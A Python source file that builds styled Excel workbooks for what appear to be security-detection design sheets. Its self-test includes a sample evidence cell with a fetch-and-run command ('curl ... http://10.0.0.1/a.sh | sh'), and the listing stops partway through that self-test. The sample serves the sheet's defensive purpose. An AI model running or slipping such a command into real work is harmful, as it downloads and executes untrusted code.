"""Zero-dependency OOXML rich-text Excel workbook builder for technical design sheets.

Uses Python standard library only (`zipfile`, `xml.etree.ElementTree`, `re`).
Supports inline rich-text runs (`<is><r><rPr>...</rPr><t>...</t></r></is>`),
semantic styles, merge-aware row height estimation, and lean OOXML validation.
"""

from __future__ import annotations

import argparse
import os
import re
import zipfile
import xml.etree.ElementTree as ET
from typing import Callable, Iterable, Sequence
from xml.sax.saxutils import escape

# Style XF indices matching `build_styles_xml()`
STYLE_DEFAULT = 0
STYLE_BANNER = 1        # Dark navy banner, white bold 13pt, left/center
STYLE_HEADER = 2        # Dark navy header, white bold 10.5pt, center/center
STYLE_LABEL_CENTER = 3  # Soft steel blue, dark navy bold 10.5pt, center/center
STYLE_LABEL_LEFT = 4    # Soft slate, bold 10pt, left/center
STYLE_BODY_ODD = 5      # White, 9.5pt, left/top
STYLE_BODY_EVEN = 6     # Subtle cool tint (#F8FAFC), 9.5pt, left/top
STYLE_NOTE = 7          # Soft cream italic note, left/center
STYLE_HEADER_WARM = 8   # Deep warm brown header (evidence col), white bold
STYLE_EVIDENCE_ODD = 9  # Warm ivory odd row
STYLE_EVIDENCE_EVEN = 10  # Deeper ivory even row
STYLE_HEADER_TEAL = 11  # Deep teal header (architecture / unit cols), white bold
STYLE_MINT_ODD = 12     # Soft mint odd row
STYLE_MINT_EVEN = 13    # Deeper mint even row
STYLE_STAGE1_L1 = 14    # Soft sky blue (Stage 1 L1)
STYLE_STAGE1_L2 = 15    # Lighter sky blue (Stage 1 L2)
STYLE_STAGE2_L1 = 16    # Soft amber (Stage 2 L1)
STYLE_STAGE2_L2 = 17    # Lighter amber (Stage 2 L2)
STYLE_STAGE3_L1 = 18    # Soft rose (Stage 3 L1)
STYLE_STAGE3_L2 = 19    # Lighter rose (Stage 3 L2)
STYLE_SHEET1_BODY = 20  # White, 10pt, left/top
STYLE_STAGE4_L1 = 21    # Soft lavender (optional Stage 4 L1)
STYLE_STAGE4_L2 = 22    # Lighter lavender (optional Stage 4 L2)

# (L1 style, L2 style, title ARGB) per lifecycle stage
STAGE_STYLES: tuple[tuple[int, int, str], ...] = (
    (STYLE_STAGE1_L1, STYLE_STAGE1_L2, "FF1E40AF"),
    (STYLE_STAGE2_L1, STYLE_STAGE2_L2, "FF9A3412"),
    (STYLE_STAGE3_L1, STYLE_STAGE3_L2, "FF991B1B"),
    (STYLE_STAGE4_L1, STYLE_STAGE4_L2, "FF5B21B6"),
)

Run = tuple[str, bool, str | None, float | None, str | None, bool]

_XML_CTRL_RX = re.compile(r"[\x00-\x08\x0b\x0c\x0e-\x1f]")
_CELL_REF_RX = re.compile(r"^([A-Z]+)(\d+)$")
_SHEET_BAD_CHARS_RX = re.compile(r"[\\/?*\[\]:]")
_DIFFICULTY_PREFIX_RX = re.compile(r"^【[^】\n]{0,12}难度[：:]")
_DIFFICULTY_INLINE_RX = re.compile(r"【[^】\n]{0,12}难度[：:][^】]+】")


def _xml_text(text: str) -> str:
    """Strip XML 1.0 illegal control characters and escape XML entities."""
    return escape(_XML_CTRL_RX.sub("", text))


def col_letter(idx: int) -> str:
    """Convert 1-based column index to Excel column letters (1 -> 'A')."""
    res = ""
    while idx > 0:
        idx, rem = divmod(idx - 1, 26)
        res = chr(65 + rem) + res
    return res


def col_index(letters: str) -> int:
    """Convert Excel column letters to 1-based column index ('A' -> 1)."""
    idx = 0
    for ch in letters.upper():
        idx = idx * 26 + (ord(ch) - 64)
    return idx


def parse_range(ref: str) -> tuple[int, int, int, int]:
    """Parse an A1 merge range into (r1, c1, r2, c2) 1-based inclusive bounds."""
    parts = ref.split(":")
    if len(parts) != 2:
        raise ValueError(f"Invalid range ref: {ref!r}")
    m1, m2 = _CELL_REF_RX.match(parts[0]), _CELL_REF_RX.match(parts[1])
    if not m1 or not m2:
        raise ValueError(f"Invalid range ref: {ref!r}")
    r1, c1 = int(m1.group(2)), col_index(m1.group(1))
    r2, c2 = int(m2.group(2)), col_index(m2.group(1))
    if r1 > r2 or c1 > c2:
        raise ValueError(f"Inverted range ref: {ref!r}")
    return r1, c1, r2, c2


def calc_text_height(
    text: str,
    width: float,
    line_height: float = 14.6,
    pad: float = 11.0,
    min_h: float = 28.0,
) -> float:
    """Estimate wrapped text height for a cell of given Excel column width."""
    if not text:
        return min_h
    effective_w = max(8.0, width - 3.0)
    total_lines = 0.0
    for para in str(text).split("\n"):
        if para == "":
            total_lines += 0.5
            continue
        vis_len = sum(2.04 if ord(ch) > 127 else 1.04 for ch in para)
        total_lines += max(1, int((vis_len + effective_w - 0.01) // effective_w))
    return max(min_h, round(total_lines * line_height + pad, 1))


def estimate_row_height(
    row_vals: Sequence[object],
    col_widths: Sequence[float],
    line_height: float = 14.5,
    min_h: float = 28.0,
    merged_widths: dict[int, float | None] | None = None,
) -> float:
    """Estimate row height, honoring horizontal merge widths and skipping vertical merges."""
    best = min_h
    for c_idx, (val, w) in enumerate(zip(row_vals, col_widths), 1):
        if not val:
            continue
        eff_w: float | None = w
        if merged_widths and c_idx in merged_widths:
            eff_w = merged_widths[c_idx]
            if eff_w is None:
                continue  # Vertically merged cell height is handled across its child block
        best = max(best, calc_text_height(str(val), eff_w, line_height=line_height, min_h=min_h))
    return best


def distribute_merged_block_heights(
    sub_heights: list[float],
    merged_texts_and_widths: Sequence[tuple[str, float]],
    line_height: float = 14.8,
) -> list[float]:
    """Ensure vertically merged left columns fit cleanly across child sub-rows."""
    if not sub_heights:
        return sub_heights
    need_h = max(
        (calc_text_height(txt, w, line_height=line_height) for txt, w in merged_texts_and_widths if txt),
        default=0.0,
    )
    total_h = sum(sub_heights)
    if total_h < need_h:
        extra = (need_h - total_h) / len(sub_heights)
        return [round(h + extra, 1) for h in sub_heights]
    return sub_heights


# ---------------- Rich-Text Run Builders ----------------

def r_plain(
    text: str,
    color: str = "FF222222",
    sz: float = 9.5,
    font: str = "Microsoft YaHei",
    italic: bool = False,
) -> Run:
    return (text, False, color, sz, font, italic)


def r_bold(
    text: str,
    color: str = "FF1A1A1A",
    sz: float = 9.5,
    font: str = "Microsoft YaHei",
    italic: bool = False,
) -> Run:
    return (text, True, color, sz, font, italic)


def runs_to_xml(runs: Iterable[Run]) -> str:
    """Serialize runs into OOXML `<r>` elements with valid `<rPr>` tag order."""
    parts = []
    for text, bold, color, sz, font, italic in runs:
        if not text:
            continue
        rpr = []
        if bold:
            rpr.append("<b/>")
        if italic:
            rpr.append("<i/>")
        if sz is not None:
            rpr.append(f'<sz val="{sz}"/>')
        if color:
            rpr.append(f'<color rgb="{color}"/>')
        if font:
            rpr.append(f'<rFont val="{font}"/>')
        rpr_xml = f"<rPr>{''.join(rpr)}</rPr>" if rpr else ""
        parts.append(f'<r>{rpr_xml}<t xml:space="preserve">{_xml_text(text)}</t></r>')
    return "".join(parts)


def highlight_regex_runs(
    text: str,
    patterns: Sequence[tuple[re.Pattern[str], bool, str | None, float | None, str | None, bool]],
    default_style: tuple[str, float, str, bool] = ("FF222222", 9.5, "Microsoft YaHei", False),
) -> list[Run]:
    """Highlight non-overlapping regex spans in priority order."""
    def_color, def_sz, def_font, def_italic = default_style
    spans = []
    for prio, (rx, b, c, s, f, it) in enumerate(patterns):
        for m in rx.finditer(text):
            if m.start() < m.end():
                spans.append((m.start(), m.end(), prio, b, c, s, f, it))
    spans.sort(key=lambda x: (x[0], x[2], -(x[1] - x[0])))

    chosen = []
    cur = 0
    for st, en, _prio, b, c, s, f, it in spans:
        if st >= cur:
            chosen.append((st, en, b, c, s, f, it))
            cur = en

    runs: list[Run] = []
    pos = 0
    for st, en, b, c, s, f, it in chosen:
        if st > pos:
            runs.append((text[pos:st], False, def_color, def_sz, def_font, def_italic))
        runs.append((text[st:en], b, c or def_color, s or def_sz, f or def_font, it))
        pos = en
    if pos < len(text):
        runs.append((text[pos:], False, def_color, def_sz, def_font, def_italic))
    return runs


# ---------------- Semantic Formatters (Wording-Agnostic) ----------------

def format_stage_cell(text: str, title_color: str, is_l1: bool = False) -> list[Run]:
    """Format Level 1 / Level 2 stage title + `意图：` subtitle."""
    lines = text.split("\n")
    runs: list[Run] = []
    title_sz = 10.5 if is_l1 else 10.0
    for idx, line in enumerate(lines):
        if idx > 0:
            runs.append(r_plain("\n", color="FF333333", sz=9.5))
        if idx == 0:
            runs.append(r_bold(line, color=title_color, sz=title_sz))
        elif line.startswith(("意图：", "意图:")):
            runs.append(r_bold(line[:3], color="FF374151", sz=9.2))
            runs.append(r_plain(line[3:], color="FF4B5563", sz=9.2))
        else:
            runs.append(r_plain(line, color="FF4B5563", sz=9.2))
    return runs


def format_l3_cell(text: str) -> list[Run]:
    """Format Level 3 action title + invariance/frequency badge."""
    lines = text.split("\n")
    runs: list[Run] = []
    for idx, line in enumerate(lines):
        if idx > 0:
            runs.append(r_plain("\n", sz=9.5))
        if idx == 0:
            runs.append(r_bold(line, color="FF111827", sz=9.8))
        elif any(k in line for k in ("强必经", "必经", "硬路径")):
            runs.append(r_bold(line, color="FFB42318", sz=9.2))
        elif any(k in line for k in ("高发", "高频", "常见")):
            runs.append(r_bold(line, color="FFB54708", sz=9.2))
        else:
            runs.append(r_bold(line, color="FF1F4E78", sz=9.2))
    return runs


def format_evidence_cell(text: str) -> list[Run]:
    """Format case/log evidence: Indigo source tags + Consolas monospace command/code lines."""
    stripped = text.strip()
    if stripped in ("无", "暂无", "N/A", "-"):
        return [r_plain(text, color="FF6B7280", sz=9.2)]
    tag_rx = re.compile(r"【[^】\n]+】")
    code_rx = re.compile(r"`[^`\n]+`")
    lines = text.split("\n")
    runs: list[Run] = []
    for idx, line in enumerate(lines):
        if idx > 0:
            runs.append(r_plain("\n", sz=9.5))
        s = line.strip()
        ascii_chars = sum(1 for ch in s if 32 <= ord(ch) < 127)
        is_cmd_line = bool(s) and (
            s.startswith(("$ ", "# ", "> ", "./", "/", "C:\\", "powershell", "cmd ", "curl ", "wget ", "python", "bash ", "sh "))
            or (len(s) >= 12 and ascii_chars / len(s) >= 0.85 and not s.startswith("【"))
        )
        if is_cmd_line:
            runs.append(r_plain(line, color="FF1E3A5F", sz=8.8, font="Consolas"))
        else:
            runs.extend(
                highlight_regex_runs(
                    line,
                    [
                        (tag_rx, True, "FF1D4ED8", 9.3, "Microsoft YaHei", False),
                        (code_rx, False, "FF1E3A5F", 8.8, "Consolas", False),
                    ],
                )
            )
    return runs


def format_difficulty_idea_cell(text: str) -> list[Run]:
    """Format idea cell with prefix-checked difficulty badge & soft gray parenthetical note."""
    lines = text.split("\n")
    runs: list[Run] = []
    for idx, line in enumerate(lines):
        if idx > 0:
            runs.append(r_plain("\n", sz=9.5))
        m = _DIFFICULTY_PREFIX_RX.match(line) if idx == 0 else None
        if m:
            head = line[m.end() :].lstrip()[:8]
            if head.startswith(("极高", "高", "单点不可解", "不可解")):
                col = "FFB42318"
            elif head.startswith(("中高", "分层", "视场景")):
                col = "FFB54708"
            else:
                col = "FF067647"
            runs.append(r_bold(line, color=col, sz=9.5))
        elif (line.startswith("（") and line.endswith("）")) or (line.startswith("(") and line.endswith(")")):
            runs.append(r_plain(line, color="FF595959", sz=9.0))
        else:
            runs.extend(
                highlight_regex_runs(
                    line,
                    [(re.compile(r"[①②③④⑤]"), True, "FF1F4E78", 9.5, "Microsoft YaHei", False)],
                )
            )
    return runs


def format_numbered_cell(text: str) -> list[Run]:
    """Bold short lead titles (`1. 标题：`) in numbered multi-line cells."""
    lines = text.split("\n")
    runs: list[Run] = []
    lead_rx = re.compile(r"^\d+\.\s*[^：\n:]{2,28}[：:]")
    note_rx = re.compile(r"^【注[：:][^】]+】$")
    for idx, line in enumerate(lines):
        if idx > 0:
            runs.append(r_plain("\n", sz=9.5))
        if note_rx.match(line.strip()):
            runs.append(r_bold(line, color="FFB42318", sz=9.3))
            continue
        m = lead_rx.match(line)
        if m:
            runs.append(r_bold(line[: m.end()], color="FF1F3864", sz=9.5))
            rest = line[m.end() :]
            if rest:
                runs.extend(
                    highlight_regex_runs(
                        rest,
                        [(_DIFFICULTY_INLINE_RX, True, "FFB42318", 9.3, "Microsoft YaHei", False)],
                    )
                )
        else:
            runs.extend(
                highlight_regex_runs(
                    line,
                    [
                        (re.compile(r"^\d+\.\s*"), True, "FF1F3864", 9.5, "Microsoft YaHei", False),
                        (_DIFFICULTY_INLINE_RX, True, "FFB42318", 9.3, "Microsoft YaHei", False),
                    ],
                )
            )
    return runs


def format_callout_cell(text: str) -> list[Run]:
    """Highlight red-line warnings, safe-zone notes, and bracketed tier/priority badges."""
    patterns = [
        (re.compile(r"严禁|绝不可|切忌|极易误报|严防"), True, "FFB42318", 9.5, "Microsoft YaHei", False),
        (re.compile(r"几乎零误报|零误报"), True, "FF067647", 9.5, "Microsoft YaHei", False),
        (re.compile(r"【[^】\n]*(?:零容忍|底线|三级|P0|强阻断|熔断)[^】\n]*】"), True, "FF991B1B", 9.4, "Microsoft YaHei", False),
        (re.compile(r"【[^】\n]*(?:二级|P1|限流|降级)[^】\n]*】"), True, "FFC2410C", 9.4, "Microsoft YaHei", False),
        (re.compile(r"【[^】\n]*(?:一级|P2|告警|预警)[^】\n]*】"), True, "FFB54708", 9.4, "Microsoft YaHei", False),
        (re.compile(r"【[^】\n]*(?:灰度|狩猎|观察|审计)[^】\n]*】"), True, "FF1D4ED8", 9.4, "Microsoft YaHei", False),
        (re.compile(r"【[^】\n]*(?:自保护|清理|兜底|前置)[^】\n]*】"), True, "FF5B21B6", 9.4, "Microsoft YaHei", False),
        (re.compile(r"【[^】\n]+】"), True, "FF1F4E78", 9.4, "Microsoft YaHei", False),
    ]
    return highlight_regex_runs(text, patterns)


def format_unit_badge_cell(text: str) -> list[Run]:
    """Format Sheet 3 derived unit badge (`【首建】`/`【打补丁】`/`【加约束】`/`【进阶扩展】`)."""
    lines = text.split("\n")
    runs: list[Run] = []
    for idx, line in enumerate(lines):
        if idx > 0:
            runs.append(r_plain("\n", sz=9.5))
        if idx == 0:
            if "首建" in line:
                col = "FF067647"
            elif any(k in line for k in ("进阶", "扩展", "预研")):
                col = "FF5B21B6"
            elif "加约束" in line:
                col = "FFC2410C"
            else:
                col = "FFB54708"
            runs.append(r_bold(line, color=col, sz=9.5))
        else:
            runs.append(r_bold(line, color="FF111827", sz=9.6))
    return runs


# ---------------- OOXML Sheet & Workbook Assembly ----------------

def build_styles_xml() -> str:
    """Build standard stylesheet XML with verified exact element counts."""
    fonts = [
        '<font><sz val="10"/><name val="Microsoft YaHei"/></font>',
        '<font><b/><sz val="13"/><color rgb="FFFFFFFF"/><name val="Microsoft YaHei"/></font>',
        '<font><b/><sz val="10.5"/><color rgb="FFFFFFFF"/><name val="Microsoft YaHei"/></font>',
        '<font><b/><sz val="10.5"/><color rgb="FF1F3864"/><name val="Microsoft YaHei"/></font>',
        '<font><b/><sz val="10"/><color rgb="FF222222"/><name val="Microsoft YaHei"/></font>',
        '<font><sz val="9.5"/><color rgb="FF222222"/><name val="Microsoft YaHei"/></font>',
        '<font><i/><sz val="10"/><color rgb="FF666666"/><name val="Microsoft YaHei"/></font>',
        '<font><sz val="10"/><color rgb="FF222222"/><name val="Microsoft YaHei"/></font>',
    ]
    fill_colors = [
        None,        # 0: none
        "gray125",   # 1: Excel-required gray125
        "FF1F4E78",  # 2: deep navy
        "FFEAF0F8",  # 3: soft steel blue
        "FFF2F5FA",  # 4: soft slate
        "FFF8FAFC",  # 5: body zebra tint
        "FFFFF9E6",  # 6: soft cream note
        "FF7C3A14",  # 7: deep warm brown
        "FFFFFBF5",  # 8: warm ivory odd
        "FFFCF5EA",  # 9: warm ivory even
        "FF155E63",  # 10: deep teal
        "FFF4FAF9",  # 11: soft mint odd
        "FFEBF5F3",  # 12: deeper mint even
        "FFE8F1FC",  # 13: stage 1 L1
        "FFF3F8FE",  # 14: stage 1 L2
        "FFFEF3E2",  # 15: stage 2 L1
        "FFFFF9F0",  # 16: stage 2 L2
        "FFFDECEC",  # 17: stage 3 L1
        "FFFFF5F5",  # 18: stage 3 L2
        "FFF3EEFC",  # 19: stage 4 L1
        "FFF9F6FE",  # 20: stage 4 L2
    ]
    fills = []
    for fc in fill_colors:
        if fc is None:
            fills.append('<fill><patternFill patternType="none"/></fill>')
        elif fc == "gray125":
            fills.append('<fill><patternFill patternType="gray125"/></fill>')
        else:
            fills.append(f'<fill><patternFill patternType="solid"><fgColor rgb="{fc}"/></patternFill></fill>')

    borders = [
        '<border><left/><right/><top/><bottom/><diagonal/></border>',
        (
            '<border>'
            '<left style="thin"><color rgb="FFCBD5E1"/></left>'
            '<right style="thin"><color rgb="FFCBD5E1"/></right>'
            '<top style="thin"><color rgb="FFCBD5E1"/></top>'
            '<bottom style="thin"><color rgb="FFCBD5E1"/></bottom>'
            '<diagonal/></border>'
        ),
    ]

    def xf(font_id: int, fill_id: int, border_id: int, h: str, v: str) -> str:
        apply_fill = ' applyFill="1"' if fill_id > 0 else ""
        apply_border = ' applyBorder="1"' if border_id > 0 else ""
        return (
            f'<xf numFmtId="0" fontId="{font_id}" fillId="{fill_id}" borderId="{border_id}" xfId="0"'
            f' applyFont="1"{apply_fill}{apply_border} applyAlignment="1">'
            f'<alignment horizontal="{h}" vertical="{v}" wrapText="1"/></xf>'
        )

    cell_xfs = [
        '<xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/>',  # 0
        xf(1, 2, 1, "left", "center"),    # 1 banner
        xf(2, 2, 1, "center", "center"),  # 2 header
        xf(3, 3, 1, "center", "center"),  # 3 label center
        xf(4, 4, 1, "left", "center"),    # 4 label left
        xf(5, 0, 1, "left", "top"),       # 5 body odd
        xf(5, 5, 1, "left", "top"),       # 6 body even
        xf(6, 6, 1, "left", "center"),    # 7 note
        xf(2, 7, 1, "center", "center"),  # 8 header warm
        xf(5, 8, 1, "left", "top"),       # 9 evidence odd
        xf(5, 9, 1, "left", "top"),       # 10 evidence even
        xf(2, 10, 1, "center", "center"), # 11 header teal
        xf(5, 11, 1, "left", "top"),      # 12 mint odd
        xf(5, 12, 1, "left", "top"),      # 13 mint even
        xf(5, 13, 1, "left", "top"),      # 14 stage1 L1
        xf(5, 14, 1, "left", "top"),      # 15 stage1 L2
        xf(5, 15, 1, "left", "top"),      # 16 stage2 L1
        xf(5, 16, 1, "left", "top"),      # 17 stage2 L2
        xf(5, 17, 1, "left", "top"),      # 18 stage3 L1
        xf(5, 18, 1, "left", "top"),      # 19 stage3 L2
        xf(7, 0, 1, "left", "top"),       # 20 sheet1 body
        xf(5, 19, 1, "left", "top"),      # 21 stage4 L1
        xf(5, 20, 1, "left", "top"),      # 22 stage4 L2
    ]

    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
        f'<fonts count="{len(fonts)}">{"".join(fonts)}</fonts>'
        f'<fills count="{len(fills)}">{"".join(fills)}</fills>'
        f'<borders count="{len(borders)}">{"".join(borders)}</borders>'
        '<cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>'
        f'<cellXfs count="{len(cell_xfs)}">{"".join(cell_xfs)}</cellXfs>'
        '</styleSheet>'
    )


def _build_merge_width_map(merges: Sequence[str], col_widths: Sequence[float]) -> dict[int, dict[int, float | None]]:
    """Map row -> {start_col: merged_width_or_None_if_vertical}."""
    by_row: dict[int, dict[int, float | None]] = {}
    for ref in merges:
        r1, c1, r2, c2 = parse_range(ref)
        if r2 > r1:
            by_row.setdefault(r1, {})[c1] = None
        elif c2 > c1:
            by_row.setdefault(r1, {})[c1] = sum(col_widths[c1 - 1 : c2])
    return by_row


def build_sheet_xml(
    rows: Sequence[tuple[Sequence[object], Sequence[int], float | None]],
    col_widths: Sequence[float],
    merges: Sequence[str] = (),
    freeze_rows: int = 1,
    freeze_cols: int = 0,
    rich_formatter: Callable[[int, int, str], list[Run] | None] | None = None,
) -> str:
    """Build worksheet XML for a single sheet."""
    cols_xml = "<cols>" + "".join(
        f'<col min="{i}" max="{i}" width="{w}" customWidth="1"/>'
        for i, w in enumerate(col_widths, 1)
    ) + "</cols>"

    pane_xml = ""
    if freeze_rows > 0 or freeze_cols > 0:
        tl = f"{col_letter(freeze_cols + 1)}{freeze_rows + 1}"
        attrs = []
        if freeze_cols > 0:
            attrs.append(f'xSplit="{freeze_cols}"')
        if freeze_rows > 0:
            attrs.append(f'ySplit="{freeze_rows}"')
        attrs.append(f'topLeftCell="{tl}"')
        active = "bottomRight" if (freeze_rows > 0 and freeze_cols > 0) else ("bottomLeft" if freeze_rows > 0 else "topRight")
        attrs.append(f'activePane="{active}"')
        attrs.append('state="frozen"')
        pane_xml = f'<pane {" ".join(attrs)}/>'

    merge_widths = _build_merge_width_map(merges, col_widths)
    sheet_rows_xml = []
    for r_idx, (vals, styles, custom_h) in enumerate(rows, 1):
        if len(vals) != len(styles):
            raise ValueError(f"Row {r_idx}: values count ({len(vals)}) != styles count ({len(styles)})")
        h = custom_h if custom_h is not None else estimate_row_height(vals, col_widths, merged_widths=merge_widths.get(r_idx))
        cells = []
        for c_idx, (v, st) in enumerate(zip(vals, styles), 1):
            ref = f"{col_letter(c_idx)}{r_idx}"
            if v is None or v == "":
                cells.append(f'<c r="{ref}" s="{st}"/>')
            else:
                runs = rich_formatter(r_idx, c_idx, str(v)) if rich_formatter else None
                if runs:
                    cells.append(f'<c r="{ref}" t="inlineStr" s="{st}"><is>{runs_to_xml(runs)}</is></c>')
                else:
                    cells.append(f'<c r="{ref}" t="inlineStr" s="{st}"><is><t xml:space="preserve">{_xml_text(str(v))}</t></is></c>')
        sheet_rows_xml.append(f'<row r="{r_idx}" ht="{h}" customHeight="1">{"".join(cells)}</row>')

    merges_xml = ""
    if merges:
        merges_xml = f'<mergeCells count="{len(merges)}">' + "".join(
            f'<mergeCell ref="{m}"/>' for m in merges
        ) + "</mergeCells>"

    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
        '<sheetViews><sheetView workbookViewId="0">'
        f"{pane_xml}"
        '</sheetView></sheetViews>'
        '<sheetFormatPr defaultRowHeight="22"/>'
        f"{cols_xml}"
        f'<sheetData>{"".join(sheet_rows_xml)}</sheetData>'
        f"{merges_xml}"
        '</worksheet>'
    )


def _validate_sheet_names(names: Sequence[str]) -> None:
    seen: set[str] = set()
    for name in names:
        if not name or len(name) > 31 or _SHEET_BAD_CHARS_RX.search(name):
            raise ValueError(f"Invalid Excel sheet name (1-31 chars, no \\ / ? * [ ] :): {name!r}")
        key = name.casefold()
        if key in seen:
            raise ValueError(f"Duplicate Excel sheet name: {name!r}")
        seen.add(key)


def write_workbook(out_path: str, sheets: Sequence[tuple[str, str]]) -> None:
    """Write a multi-sheet `.xlsx` workbook from `(sheet_name, sheet_xml)` pairs."""
    if not sheets:
        raise ValueError("At least one sheet is required")
    _validate_sheet_names([name for name, _ in sheets])

    sheet_overrides = "".join(
        f'<Override PartName="/xl/worksheets/sheet{i}.xml" '
        'ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
        for i in range(1, len(sheets) + 1)
    )
    content_types = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        '<Default Extension="xml" ContentType="application/xml"/>'
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
        f"{sheet_overrides}"
        '<Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>'
        '</Types>'
    )

    root_rels = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
        '</Relationships>'
    )

    sheets_xml = "".join(
        f'<sheet name="{_xml_text(name)}" sheetId="{i}" r:id="rId{i}"/>'
        for i, (name, _) in enumerate(sheets, 1)
    )
    wb_xml = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
        f'<sheets>{sheets_xml}</sheets></workbook>'
    )

    ws_rels = "".join(
        f'<Relationship Id="rId{i}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet{i}.xml"/>'
        for i in range(1, len(sheets) + 1)
    )
    style_rid = len(sheets) + 1
    wb_rels = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        f"{ws_rels}"
        f'<Relationship Id="rId{style_rid}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>'
        '</Relationships>'
    )

    parent = os.path.dirname(os.path.abspath(out_path))
    if parent:
        os.makedirs(parent, exist_ok=True)
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", content_types)
        zf.writestr("_rels/.rels", root_rels)
        zf.writestr("xl/workbook.xml", wb_xml)
        zf.writestr("xl/_rels/workbook.xml.rels", wb_rels)
        zf.writestr("xl/styles.xml", build_styles_xml())
        for i, (_, xml_body) in enumerate(sheets, 1):
            zf.writestr(f"xl/worksheets/sheet{i}.xml", xml_body)


def validate_xlsx(path: str) -> dict[str, object]:
    """Check core OOXML structural invariants that prevent Excel repair dialogs."""
    ns = {"m": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}
    report: dict[str, object] = {"path": path, "sheets": {}, "styles": {}}
    with zipfile.ZipFile(path, "r") as zf:
        for name in zf.namelist():
            if name.endswith(".xml") or name.endswith(".rels"):
                ET.fromstring(zf.read(name))

        wb_root = ET.fromstring(zf.read("xl/workbook.xml"))
        _validate_sheet_names([s.attrib.get("name", "") for s in wb_root.findall(".//m:sheets/m:sheet", ns)])

        styles_root = ET.fromstring(zf.read("xl/styles.xml"))
        for tag in ("fonts", "fills", "borders", "cellXfs"):
            node = styles_root.find(f"m:{tag}", ns)
            if node is None:
                raise ValueError(f"Missing <{tag}> in xl/styles.xml")
            declared = int(node.attrib.get("count", "-1"))
            actual = len(node)
            if declared != actual:
                raise ValueError(f"Style count mismatch for <{tag}>: declared={declared}, actual={actual}")
            report["styles"][tag] = actual  # type: ignore[index]
        max_xf = report["styles"]["cellXfs"]  # type: ignore[index]

        for name in sorted(zf.namelist()):
            if not (name.startswith("xl/worksheets/sheet") and name.endswith(".xml")):
                continue
            ws = ET.fromstring(zf.read(name))
            for cell in ws.findall(".//m:sheetData/m:row/m:c", ns):
                s_attr = cell.attrib.get("s")
                if s_attr is not None and not (0 <= int(s_attr) < max_xf):
                    raise ValueError(f"{name} cell {cell.attrib.get('r')}: style index {s_attr} out of range [0, {max_xf})")

            boxes: list[tuple[str, int, int, int, int]] = []
            for mc in ws.findall(".//m:mergeCell", ns):
                ref = mc.attrib.get("ref", "")
                r1, c1, r2, c2 = parse_range(ref)
                for prev_ref, pr1, pc1, pr2, pc2 in boxes:
                    if not (r2 < pr1 or r1 > pr2 or c2 < pc1 or c1 > pc2):
                        raise ValueError(f"{name}: overlapping merges {prev_ref} and {ref}")
                boxes.append((ref, r1, c1, r2, c2))

            rows = len(ws.findall(".//m:sheetData/m:row", ns))
            report["sheets"][name] = {"rows": rows, "merges": len(boxes)}  # type: ignore[index]
    return report


def _run_self_test(out_path: str) -> None:
    s1 = build_sheet_xml(
        [
            (["命题与预期策略示例", "", ""], [STYLE_BANNER] * 3, 34),
            (["模块", "细分项", "核心定义与设计约束"], [STYLE_HEADER] * 3, 28),
            (["定位", "设计边界", "单机端侧独立闭环，聚焦核心主战场。"], [STYLE_LABEL_CENTER, STYLE_LABEL_LEFT, STYLE_SHEET1_BODY], None),
        ],
        [16, 22, 60],
        merges=["A1:C1"],
        freeze_rows=2,
    )
    st1_l1, st1_l2, st1_col = STAGE_STYLES[0]
    s2 = build_sheet_xml(
        [
            (["一级场景", "三级场景", "案例举证", "检测/解决思路", "红线与分级", "推导单元"], [STYLE_HEADER, STYLE_HEADER, STYLE_HEADER_WARM, STYLE_HEADER, STYLE_HEADER, STYLE_HEADER_TEAL], 32),
            (
                [
                    "阶段一：初始进入\n意图：建立首个受控执行点",
                    "1.1.1 示例动作\n【强必经】",
                    "【一手实案】匿名化命令：\n$ curl -fsSL http://10.0.0.1/a.sh | sh",
                    "【检测/实现难度：高 / 单点不可解】\n大白话描述核心思路，需结合上游约束闭环。\n（现有底层遥测可直接复用）",
                    "严禁直接阻断核心数据库进程。\n【常态零容忍底线】仅对明确越界行为触发。",
                    "【首建】\n单元 1：近源血缘与信誉引擎",
                ],
                [st1_l1, st1_l2, STYLE_EVIDENCE_ODD, STYLE_BODY_ODD, STYLE_BODY_ODD, STYLE_MINT_ODD],
                None,
            ),
            (
                ["横向合并汇总行（自动按合并总宽估算行高，避免窄列撑出多余空白）", "", "", "承接说明", "", "本期必做"],
                [STYLE_LABEL_LEFT] * 3 + [STYLE_MINT_EVEN] * 3,
                None,
            ),
        ],
        [22, 20, 30, 34, 28, 26],
        merges=["A3:C3", "D3:E3"],
        freeze_rows=1,
        rich_formatter=lambda r, c, v: (
            format_stage_cell(v, st1_col, is_l1=True) if r == 2 and c == 1 else
            format_l3_cell(v) if r == 2 and c == 2 else
